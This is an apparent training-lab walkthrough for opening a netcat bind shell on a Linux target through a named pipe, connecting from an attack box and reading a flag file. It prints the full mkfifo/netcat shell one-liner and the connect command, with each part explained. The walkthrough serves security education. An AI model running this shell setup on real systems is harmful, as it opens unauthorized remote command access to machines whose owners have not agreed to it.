## Lab Walkthrough: Bind Shell Setup (Section 4)

### Objective
Establish a **Bind Shell** on a Linux target machine using `netcat` (`nc`) and a named pipe (`mkfifo`), connect to it from the attack box, and retrieve a file from the target system.

---

### Step-by-Step Execution

#### 1. Access the Target Machine (Initial Foothold)
Connect to the target Linux host via SSH:
```bash
ssh htb-student@<TARGET_IP>
```

#### 2. Start the Bind Shell Listener on the Target
Since standard Netcat versions often disable the `-e` execution flag, create a named pipe (`/tmp/f`) to redirect input and output between `/bin/bash` and a Netcat listener on port `7777`:
```bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -lvnp 7777 > /tmp/f
```
* `rm -f /tmp/f; mkfifo /tmp/f`: Removes any existing file and creates a clean FIFO named pipe.
* `cat /tmp/f | /bin/bash -i 2>&1`: Feeds incoming commands from the pipe into an interactive Bash shell and captures both `stdout` and `stderr`.
* `nc -lvnp 7777 > /tmp/f`: Listens on port `7777`, sends shell output to the connected attacker, and loops incoming commands back into `/tmp/f`.

#### 3. Connect to the Bind Shell from the Attack Box
From the Kali / Pwnbox terminal, connect directly to the target's IP address and listening port:
```bash
nc -nv <TARGET_IP> 7777
```

#### 4. Verify Shell Access & Enumerate
Once the shell prompt appears on the attack box, verify execution and read the target file:
```bash
whoami
cat /customscripts/flag.txt
```

---

### Key Takeaways
* **Port Matching:** In a bind shell, the attacker must connect to the exact port opened by the listener on the target (e.g., if the target listens with `nc -lvnp 8888`, the attacker connects to port `8888`).
* **Cleanup:** Always remove temporary named pipes (`rm -f /tmp/f`) after completing an engagement to keep the target clean.
